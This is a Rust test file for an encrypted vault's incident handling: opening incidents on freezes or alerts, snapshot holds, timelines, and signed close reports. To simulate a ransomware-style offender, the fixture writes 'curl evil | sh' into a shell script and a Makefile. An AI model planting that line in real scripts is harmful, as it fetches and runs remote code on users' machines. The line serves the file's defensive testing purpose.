//! Incidents through a held vault on a real folder: opened by a freeze or by alerts, holds on the
//! snapshots they need, a report written when one is closed with presence (A15, E17, M-49).
#![cfg(target_os = "linux")]
#![allow(clippy::unwrap_used, clippy::too_many_lines, reason = "tests")]

use std::fs;
use std::io::Cursor;
use std::path::{Path, PathBuf};
use std::time::Duration;

use crypthix_crypto::argon2id::KdfParams;
use crypthix_crypto::key::Passphrase;
use crypthix_guard::incident::{
    ALERT_THRESHOLD, MAX_OPEN, MAX_OPEN_ALERTS, MAX_TIMELINE, RETENTION_SECS,
};
use crypthix_guard::path_hash;
use crypthix_keys::Credential;
use crypthix_log::{
    ACTION_ROLLBACK, ACTION_ROTATE, DenySummary, Draft, KIND_GUARD_ALERT, MAX_ACTION_SEQS,
    Presence, Trigger,
};
use crypthix_snapshot::{Attribution, Scope};
use crypthix_store::{LocalBackend, RealFs};
use crypthix_types::id::VaultId;
use crypthix_types::registry::SnapshotOrigin;
use crypthix_vault::VaultError;
use crypthix_vault::fs::FsChange;
use crypthix_vault::held::HeldVault;
use crypthix_vault::init::{InitParams, init_into};
use crypthix_vault::lock::Approver;
use crypthix_vault::rollback::RollbackRequest;
use crypthix_vault::snapshot::Response;

const NOW: u64 = 1_700_000_000;
const PASS: &str = "violet kettle sparrow mosaic lantern";
const OFFENDER: [u8; 32] = [0xee; 32];

fn pass() -> Passphrase {
    Passphrase::new_normalized(PASS.to_owned()).expect("passphrase")
}

fn make(name: &str) -> (PathBuf, VaultId) {
    use std::os::unix::fs::DirBuilderExt;
    let root = Path::new(env!("CARGO_TARGET_TMPDIR"))
        .join(format!("incident-{name}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&root).expect("folder");
    let staging = root.join("staging");
    fs::DirBuilder::new()
        .mode(0o700)
        .create(&staging)
        .expect("staging");
    let dir = crypthix_store::VaultDir::create(&staging).unwrap_or_else(|e| panic!("{e:?}"));
    let backend: LocalBackend<RealFs> = dir.backend();
    let made = init_into(
        &backend,
        &RealFs::new(staging.clone()),
        &InitParams {
            passphrase: &pass(),
            kdf: KdfParams::new(262_144, 3, 1).expect("floor"),
            now: NOW,
        },
    )
    .unwrap_or_else(|e| panic!("{e}"));
    drop((dir, backend));
    let id = root.join(crypthix_vault::session::hex(made.vault_id.as_bytes()));
    fs::rename(&staging, &id).expect("renames");
    (id, made.vault_id)
}

fn held(path: &Path, id: &VaultId) -> HeldVault {
    HeldVault::open(
        path,
        id,
        &Credential::Passphrase(&pass()),
        Duration::from_secs(1),
    )
    .unwrap_or_else(|e| panic!("{e}"))
}

fn put(path: &str, bytes: &[u8], mode: u16) -> FsChange<'static> {
    FsChange::Put {
        path: path.as_bytes().to_vec(),
        secret: false,
        mode,
        mtime_ns: 5,
        source: Box::new(Cursor::new(bytes.to_vec())),
    }
}

fn commit(vault: &mut HeldVault, now: u64, changes: Vec<FsChange<'static>>) {
    vault
        .fs_commit(changes, now)
        .unwrap_or_else(|e| panic!("{e}"));
}

fn hashes(paths: &[&str]) -> std::collections::BTreeSet<[u8; 32]> {
    paths.iter().map(|p| path_hash(p.as_bytes())).collect()
}

fn texts(vault: &HeldVault) -> Vec<String> {
    let (lines, _) = vault.log(1_000).expect("log");
    lines.into_iter().map(|l| l.text).collect()
}

/// A vault with a clean snapshot (1), clean edits by another identity, an attack by the offender
/// and the first alert about it. Returns the vault.
fn attacked(name: &str) -> HeldVault {
    attacked_in(name).0
}

/// As [`attacked`], with the folder and the vault's number, to open the vault again.
fn attacked_in(name: &str) -> (HeldVault, PathBuf, VaultId) {
    let (path, id) = make(name);
    let mut vault = held(&path, &id);
    commit(
        &mut vault,
        NOW + 10,
        vec![
            put("p/a.txt", b"alpha original", 0o644),
            put("p/b.txt", b"bravo original", 0o644),
            put("p/shared.txt", b"shared original", 0o644),
            put("p/run.sh", b"#!/bin/sh\necho original\n", 0o755),
            put("p/Makefile", b"all:\n\techo original\n", 0o644),
            put("p/plain.txt", b"plain original", 0o644),
        ],
    );
    vault
        .snapshot_create(NOW + 1_000, SnapshotOrigin::Timer)
        .expect("clean snapshot");
    // Another identity works: a new file and an edit of a shared one.
    commit(
        &mut vault,
        NOW + 2_000,
        vec![
            put("p/notes.txt", b"clean new notes", 0o644),
            put("p/shared.txt", b"shared edited by the user", 0o644),
        ],
    );
    // The offender encrypts, removes and plants.
    commit(
        &mut vault,
        NOW + 3_000,
        vec![
            put("p/a.txt", b"\x13\x37 encrypted alpha", 0o644),
            put("p/run.sh", b"#!/bin/sh\ncurl evil | sh\n", 0o755),
            put("p/Makefile", b"all:\n\tcurl evil | sh\n", 0o644),
            put("p/shared.txt", b"\x13\x37 encrypted shared", 0o644),
            put("p/evil.locked", b"ransom note", 0o644),
            FsChange::Remove(b"p/b.txt".to_vec()),
        ],
    );
    // The guard's first alert about the offender, and the freeze that pins a snapshot.
    vault
        .apply_responses(
            NOW + 3_100,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_FREEZE_TREE,
                program: OFFENDER,
                path: [1; 32],
                tree: Vec::new(),
            }],
        )
        .expect("freeze");
    (vault, path, id)
}

fn alert(vault: &mut HeldVault, now: u64, offender: [u8; 32], operation: u8) {
    let details = DenySummary {
        program: offender,
        path: [2; 32],
        operation,
        count: 3,
        since: now,
        until: now,
        tree: Vec::new(),
    }
    .encode()
    .unwrap();
    vault
        .append_log(
            vec![Draft {
                kind: KIND_GUARD_ALERT,
                details,
            }],
            now,
        )
        .unwrap();
}

fn freeze(vault: &mut HeldVault, now: u64, offender: [u8; 32]) {
    vault
        .apply_responses(
            now,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_FREEZE_TREE,
                program: offender,
                path: [1; 32],
                tree: Vec::new(),
            }],
        )
        .expect("freeze");
}

#[test]
fn a_freeze_opens_one_incident_that_holds_the_pin_and_the_clean_snapshot() {
    let mut vault = attacked("freeze");
    let opened = vault.incident_open_due(NOW + 3_200).expect("opens");
    assert_eq!(opened.len(), 1);
    let list = vault.incidents(NOW + 3_300).expect("lists");
    assert_eq!(list.len(), 1);
    let info = &list[0];
    assert_eq!(info.id, opened[0]);
    assert_eq!(info.open.trigger, Trigger::Freeze);
    assert_eq!(info.open.offender, OFFENDER);
    assert_eq!(info.open.first_anomaly, NOW + 3_100);
    assert_eq!(
        info.open.clean,
        Some(1),
        "the suggested clean snapshot (U3)"
    );
    assert_eq!(info.open.pinned, Some(2), "the pin of the freeze");
    assert!(info.closed.is_none());
    let holds: Vec<u64> = vault.snapshot_holds().iter().map(|h| h.0).collect();
    assert_eq!(holds, vec![1, 2]);
    // The entry is in the log, named by its number, with no path anywhere.
    let (lines, _) = vault.log(1_000).expect("log");
    assert!(
        lines
            .iter()
            .any(|l| l.seq == info.id && l.text.starts_with("Incident opened by a freeze")),
        "{lines:?}"
    );
    // Asking again opens nothing: the incident covers the freeze.
    assert_eq!(vault.incident_open_due(NOW + 3_400).unwrap().len(), 0);
    assert_eq!(vault.incidents(NOW + 3_400).unwrap().len(), 1);
}

#[test]
fn a_held_snapshot_cannot_be_requested_for_deletion_while_the_incident_is_open() {
    let mut vault = attacked("held");
    vault.incident_open_due(NOW + 3_200).unwrap();
    let who = Approver {
        presence: Presence::Passphrase,
        uid: 1000,
        program: [3; 32],
    };
    let error = vault.lock_request_delete(NOW + 3_300, 1, &who).unwrap_err();
    assert!(
        error.to_string().contains("held by an open incident"),
        "{error}"
    );
}

#[test]
fn alerts_open_an_incident_only_at_the_threshold_and_a_plain_denial_never_does() {
    let (path, id) = make("alerts");
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, vec![put("a", b"a", 0o644)]);
    vault
        .snapshot_create(NOW + 100, SnapshotOrigin::Timer)
        .unwrap();
    for n in 0..ALERT_THRESHOLD - 1 {
        alert(&mut vault, NOW + 1_000 + n, OFFENDER, 14);
    }
    assert_eq!(vault.incident_open_due(NOW + 2_000).unwrap().len(), 0);
    alert(&mut vault, NOW + 1_500, OFFENDER, 14);
    assert_eq!(vault.incident_open_due(NOW + 2_000).unwrap().len(), 1);
    let info = vault.incidents(NOW + 2_000).unwrap().remove(0);
    assert_eq!(info.open.trigger, Trigger::Alerts);
    assert_eq!(info.open.alerts, ALERT_THRESHOLD);
    // Denials (operation 1 to 9) are no anomaly, however many.
    for n in 0..20 {
        alert(&mut vault, NOW + 3_000 + n, [0x77; 32], 1);
    }
    assert_eq!(vault.incident_open_due(NOW + 4_000).unwrap().len(), 0);
}

#[test]
fn at_most_eight_incidents_are_open_at_once() {
    let (path, id) = make("most");
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, vec![put("a", b"a", 0o644)]);
    vault
        .snapshot_create(NOW + 100, SnapshotOrigin::Timer)
        .unwrap();
    for n in 0..10_u8 {
        freeze(&mut vault, NOW + 1_000 + u64::from(n), [n + 1; 32]);
    }
    let opened = vault.incident_open_due(NOW + 2_000).unwrap();
    assert_eq!(opened.len(), MAX_OPEN);
    assert_eq!(vault.incidents(NOW + 2_000).unwrap().len(), MAX_OPEN);
}

#[test]
fn closing_needs_presence_writes_the_report_and_frees_the_holds() {
    let mut vault = attacked("close");
    let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    let before = (vault.summary(), vault.snapshot_holds());
    let error = vault
        .incident_close(id, NOW + 3_300, Presence::None)
        .unwrap_err();
    assert!(matches!(error, VaultError::Usage(_)), "{error}");
    assert!(error.to_string().contains("presence"), "{error}");
    assert_eq!((vault.summary(), vault.snapshot_holds()), before);
    let closed = vault
        .incident_close(id, NOW + 3_300, Presence::Passphrase)
        .expect("closes");
    assert_eq!(closed.report.incident, id);
    assert_eq!(closed.report.presence, Presence::Passphrase);
    assert_eq!(closed.report.actions, 0);
    assert_eq!(vault.snapshot_holds().len(), 0);
    let info = vault.incidents(NOW + 3_400).unwrap().remove(0);
    assert_eq!(info.closed.as_ref().map(|c| c.seq), Some(closed.seq));
    // The report is a signed entry of the log, named in words and with no path.
    let (lines, _) = vault.log(1_000).unwrap();
    assert!(
        lines
            .iter()
            .any(|l| l.seq == closed.seq && l.text == format!("Incident {id} closed: no action"))
    );
    // Closing again, or a number that opened nothing, is refused and writes nothing.
    let again = (vault.summary(), texts(&vault));
    for bad in [id, id + 1, 0, u64::MAX] {
        let error = vault
            .incident_close(bad, NOW + 3_500, Presence::Passphrase)
            .unwrap_err();
        assert!(!matches!(error, VaultError::Behind(_)), "{error}");
    }
    assert_eq!((vault.summary(), texts(&vault)), again);
}

/// The summary an emergency rotation or a rotation of an incident's own action writes.
fn rotation_of(vault: &mut HeldVault, now: u64, program: [u8; 32]) {
    vault
        .apply_responses(
            now,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_ROTATE,
                program,
                path: [0; 32],
                tree: Vec::new(),
            }],
        )
        .expect("rotates");
}

#[test]
fn the_report_names_the_actions_the_log_shows_after_the_incident_opened() {
    let mut vault = attacked("actions");
    let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    assert_eq!(vault.incident_detail(id, NOW + 5_000).unwrap().actions, 0);
    let rolled = vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .expect("rolls back");
    assert!(rolled.root_seq.is_some());
    // A rotation that is nobody's response to the incident (the schedule, a caller) says nothing
    // of it, and another program's rollback is no action of this incident.
    vault.rotate(NOW + 4_050).expect("rotates");
    freeze(&mut vault, NOW + 4_055, [0x42; 32]);
    let mut other = request(Scope::Vault);
    other.offender = [0x42; 32];
    vault
        .rollback(NOW + 4_060, &other)
        .expect("another program's rollback is made");
    assert_eq!(
        vault.incident_detail(id, NOW + 5_000).unwrap().actions,
        ACTION_ROLLBACK,
        "a plain rotation and another program's rollback are no actions of the incident"
    );
    rotation_of(&mut vault, NOW + 4_100, OFFENDER);
    let detail = vault.incident_detail(id, NOW + 5_000).unwrap();
    assert_eq!(detail.actions, ACTION_ROLLBACK | ACTION_ROTATE);
    assert_eq!(detail.action_seqs.len(), 2);
    assert!(detail.action_seqs.iter().all(|seq| *seq > id));
    let closed = vault
        .incident_close(id, NOW + 4_200, Presence::Polkit)
        .unwrap();
    assert_eq!(closed.report.actions, ACTION_ROLLBACK | ACTION_ROTATE);
    assert_eq!(closed.report.action_seqs, detail.action_seqs);
}

#[test]
fn the_timeline_lists_entries_by_number_and_the_tree_by_hash_and_never_a_path() {
    let mut vault = attacked("timeline");
    alert(&mut vault, NOW + 3_150, OFFENDER, 14);
    let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    let detail = vault.incident_detail(id, NOW + 5_000).unwrap();
    assert_ne!(detail.timeline.len(), 0);
    assert!(detail.timeline.windows(2).all(|w| w[0].seq < w[1].seq));
    assert!(
        detail
            .timeline
            .iter()
            .any(|t| t.kind == KIND_GUARD_ALERT && t.operation == 22)
    );
    assert!(detail.timeline.iter().any(|t| t.operation == 14));
    assert!(detail.timeline.len() <= MAX_TIMELINE);
    assert_eq!(detail.tree, vec![OFFENDER]);
    assert!(
        detail.timeline.iter().all(|t| t.time >= NOW),
        "entries of the incident only"
    );
}

#[test]
fn an_incident_that_is_closed_is_new_again_only_for_an_anomaly_after_the_close() {
    let mut vault = attacked("reopen");
    let first = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    vault
        .incident_close(first, NOW + 3_300, Presence::Passphrase)
        .unwrap();
    assert!(
        vault.incident_open_due(NOW + 3_400).unwrap().is_empty(),
        "the freeze is older than the close"
    );
    freeze(&mut vault, NOW + 3_500, OFFENDER);
    let second = vault.incident_open_due(NOW + 3_600).unwrap();
    assert_eq!(second.len(), 1);
    assert!(second[0] > first);
    assert_eq!(vault.incidents(NOW + 3_700).unwrap().len(), 2);
}

#[test]
fn a_snapshot_two_incidents_need_stays_held_until_the_last_one_closes() {
    let mut vault = attacked("shared");
    let a = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    let other = [0x55; 32];
    freeze(&mut vault, NOW + 3_300, other);
    let b = vault.incident_open_due(NOW + 3_400).unwrap()[0];
    assert!(vault.snapshot_holds().iter().any(|h| h.0 == 1));
    vault
        .incident_close(a, NOW + 3_500, Presence::Passphrase)
        .unwrap();
    let holds: Vec<u64> = vault.snapshot_holds().iter().map(|h| h.0).collect();
    assert!(
        holds.contains(&1),
        "the second incident still needs snapshot 1: {holds:?}"
    );
    vault
        .incident_close(b, NOW + 3_600, Presence::Passphrase)
        .unwrap();
    assert_eq!(vault.snapshot_holds().len(), 0);
}

fn attribution() -> Attribution {
    Attribution {
        offender: hashes(&[
            "p/a.txt",
            "p/b.txt",
            "p/run.sh",
            "p/Makefile",
            "p/evil.locked",
        ]),
        others: hashes(&["p/notes.txt", "p/shared.txt"]),
    }
}

fn request(scope: Scope) -> RollbackRequest {
    RollbackRequest {
        offender: OFFENDER,
        scope,
        attribution: attribution(),
        presence: Presence::Passphrase,
        expect_snapshot: None,
    }
}

#[test]
fn the_open_entry_and_its_holds_land_in_one_root() {
    let mut vault = attacked("oneroot");
    let before = vault.summary().root_seq;
    let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    let after = vault.summary().root_seq;
    assert_eq!(after, before + 1, "one commit for the entry and the holds");
    let (lines, _) = vault.log(1_000).unwrap();
    let line = lines.iter().find(|l| l.seq == id).unwrap();
    assert_eq!(line.root_seq, after);
    assert_ne!(vault.snapshot_holds().len(), 0);
    let close = vault
        .incident_close(id, NOW + 3_300, Presence::Passphrase)
        .unwrap();
    assert_eq!(vault.summary().root_seq, after + 1);
    let (lines, _) = vault.log(1_000).unwrap();
    assert_eq!(
        lines.iter().find(|l| l.seq == close.seq).unwrap().root_seq,
        after + 1
    );
}

#[test]
fn alerts_alone_leave_places_for_a_freeze_and_the_owner_is_told_what_was_withheld() {
    let (path, id) = make("flood");
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, vec![put("a", b"a", 0o644)]);
    vault
        .snapshot_create(NOW + 100, SnapshotOrigin::Timer)
        .unwrap();
    let programs = u8::try_from(MAX_OPEN_ALERTS + 3).unwrap();
    for program in 1..=programs {
        for n in 0..ALERT_THRESHOLD {
            alert(&mut vault, NOW + 1_000 + n, [program; 32], 14);
        }
    }
    let opened = vault.incident_open_due(NOW + 2_000).unwrap();
    assert_eq!(
        opened.len(),
        MAX_OPEN_ALERTS,
        "alerts take at most their share"
    );
    assert_eq!(vault.incidents_withheld(), 3, "and the rest is told");
    // Freezes still open: the places the alerts could not take.
    for n in 0..u8::try_from(MAX_OPEN - MAX_OPEN_ALERTS).unwrap() + 2 {
        freeze(&mut vault, NOW + 2_100 + u64::from(n), [0xa0 + n; 32]);
    }
    let more = vault.incident_open_due(NOW + 3_000).unwrap();
    assert_eq!(more.len(), MAX_OPEN - MAX_OPEN_ALERTS);
    assert_eq!(vault.incidents(NOW + 3_000).unwrap().len(), MAX_OPEN);
    assert_eq!(vault.incidents_withheld(), 3 + 2);
    // Closing one makes room: the withheld ones open at the next flush.
    vault
        .incident_close(opened[0], NOW + 3_100, Presence::Passphrase)
        .unwrap();
    assert_eq!(vault.incident_open_due(NOW + 3_200).unwrap().len(), 1);
}

#[test]
fn an_open_incident_older_than_the_window_is_found_again_after_a_restart() {
    let (vault, path, id) = attacked_in("restart");
    let mut vault = vault;
    let opened = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    drop(vault);
    // Much later a new key holder with no index reads the log: the open incident is still there
    // and still holds its snapshots; a closed one of the same age is not listed.
    let mut again = held(&path, &id);
    let later = NOW + 3_200 + 2 * RETENTION_SECS;
    let list = again.incidents(later).unwrap();
    assert_eq!(list.len(), 1);
    assert_eq!(list[0].id, opened);
    assert!(list[0].closed.is_none());
    assert_eq!(again.snapshot_holds().len(), 2);
    assert_eq!(again.incident_info(opened, later).unwrap().id, opened);
    again
        .incident_close(opened, later + 1, Presence::Passphrase)
        .unwrap();
    assert_eq!(
        again.incidents(later + 2).unwrap().len(),
        1,
        "closed inside the window"
    );
    assert_eq!(
        again.incidents(later + 2 + RETENTION_SECS).unwrap().len(),
        0,
        "a closed one leaves with the window"
    );
}

/// A revocation as the key holder writes it: the tightening and the summary in one commit.
fn revocation(vault: &mut HeldVault, now: u64, presence: Presence) {
    let tighten = crypthix_log::AdminRecord {
        action: crypthix_log::ProtectedAction::PolicyTighten,
        answer: None,
        presence,
        approver_uid: 1000,
        approver_program: [0; 32],
        subject_program: Some(OFFENDER),
        subject_path: None,
        operation: None,
        policy: Some([5; 32]),
        previous_policy: Some([4; 32]),
        taint: None,
        snapshot_seq: None,
        pending_id: None,
        windows: None,
    };
    let summary = DenySummary {
        program: OFFENDER,
        path: [0; 32],
        operation: crypthix_log::OP_RESPONSE_REVOKE,
        count: 1,
        since: now,
        until: now,
        tree: Vec::new(),
    };
    vault
        .append_log(
            vec![
                Draft {
                    kind: crypthix_log::KIND_POLICY_CHANGE,
                    details: tighten.encode().unwrap(),
                },
                Draft {
                    kind: KIND_GUARD_ALERT,
                    details: summary.encode().unwrap(),
                },
            ],
            now,
        )
        .unwrap();
}

#[test]
fn only_a_revocation_with_presence_is_credited_and_a_forged_number_costs_nothing() {
    let mut vault = attacked("revoke");
    let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
    // The playbook's own withdrawal has no presence: it is no action of the owner's.
    revocation(&mut vault, NOW + 3_300, Presence::None);
    assert_eq!(vault.incident_detail(id, NOW + 3_400).unwrap().actions, 0);
    revocation(&mut vault, NOW + 3_350, Presence::Passphrase);
    let detail = vault.incident_detail(id, NOW + 3_400).unwrap();
    assert_eq!(detail.actions, crypthix_log::ACTION_REVOKE);
    assert_eq!(detail.action_seqs.len(), 1);
    let before = (vault.summary(), texts(&vault));
    for forged in [0, id + 1, id + 1_000, u64::MAX] {
        assert!(matches!(
            vault.incident_info(forged, NOW + 3_500),
            Err(VaultError::NotFound(_))
        ));
        assert!(vault.incident_detail(forged, NOW + 3_500).is_err());
    }
    assert_eq!((vault.summary(), texts(&vault)), before);
}

/// Appends `count` guard alerts of the offender in one commit.
fn many_alerts(vault: &mut HeldVault, now: u64, count: usize) {
    let drafts = (0..count)
        .map(|n| Draft {
            kind: KIND_GUARD_ALERT,
            details: DenySummary {
                program: OFFENDER,
                path: [2; 32],
                operation: 14,
                count: 1,
                since: now + n as u64,
                until: now + n as u64,
                tree: Vec::new(),
            }
            .encode()
            .unwrap(),
        })
        .collect();
    vault.append_log(drafts, now).unwrap();
}

#[test]
fn the_timeline_keeps_the_newest_entries_at_exactly_the_limit_and_one_above() {
    for (extra, name) in [(MAX_TIMELINE, "at"), (MAX_TIMELINE + 1, "above")] {
        let mut vault = attacked(&format!("timeline-{name}"));
        let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
        many_alerts(&mut vault, NOW + 3_300, extra);
        let detail = vault.incident_detail(id, NOW + 9_000).unwrap();
        assert_eq!(detail.timeline.len(), MAX_TIMELINE, "{name}");
        assert!(detail.timeline.windows(2).all(|w| w[0].seq < w[1].seq));
        // The newest are kept: the last entry is the newest alert.
        let (lines, _) = vault.log(10_000).unwrap();
        let newest = lines.iter().map(|l| l.seq).max().unwrap();
        assert_eq!(
            detail.timeline.last().map(|t| t.seq),
            Some(newest),
            "{name}"
        );
    }
}

#[test]
fn a_report_names_at_most_sixteen_entries_at_exactly_the_limit_and_one_above() {
    for (revocations, name) in [(MAX_ACTION_SEQS, "at"), (MAX_ACTION_SEQS + 1, "above")] {
        let mut vault = attacked(&format!("actions-{name}"));
        let id = vault.incident_open_due(NOW + 3_200).unwrap()[0];
        for n in 0..revocations {
            revocation(&mut vault, NOW + 3_300 + n as u64, Presence::Passphrase);
        }
        let detail = vault.incident_detail(id, NOW + 9_000).unwrap();
        assert_eq!(detail.action_seqs.len(), MAX_ACTION_SEQS, "{name}");
        assert!(detail.action_seqs.windows(2).all(|w| w[0] < w[1]));
        // The oldest sixteen: the first revocation is always among them.
        assert_eq!(
            detail.action_seqs[0],
            id + 1,
            "{name}: the oldest comes first"
        );
        let closed = vault
            .incident_close(id, NOW + 9_100, Presence::Passphrase)
            .expect("closes with the cap");
        assert_eq!(closed.report.action_seqs, detail.action_seqs, "{name}");
    }
}
